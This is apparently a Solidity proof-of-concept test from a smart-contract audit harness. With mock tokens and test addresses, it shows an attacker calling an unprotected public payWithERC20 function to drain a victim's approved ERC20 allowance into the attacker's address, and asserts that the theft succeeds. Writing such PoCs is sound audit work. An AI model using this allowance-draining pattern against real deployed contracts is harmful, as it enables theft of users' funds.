// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_580_L06_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function _setup() private {
        // admin configures payment token + create-agent cost (normal protocol setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // victim funds and approves the protocol to pull tokens during normal createAgent use
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _setup();

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        uint256 victimBefore = mockToken.balanceOf(VICTIM);

        // attacker directly invokes the unprotected public payWithERC20 to pull from victim
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 100e18, VICTIM, ATTACKER);

        uint256 victimAfter = mockToken.balanceOf(VICTIM);
        uint256 attackerAfter = mockToken.balanceOf(ATTACKER);

        assertEq(victimBefore - victimAfter, 100e18, "victim not drained");
        assertEq(attackerAfter, 100e18, "attacker did not gain");
    }
}
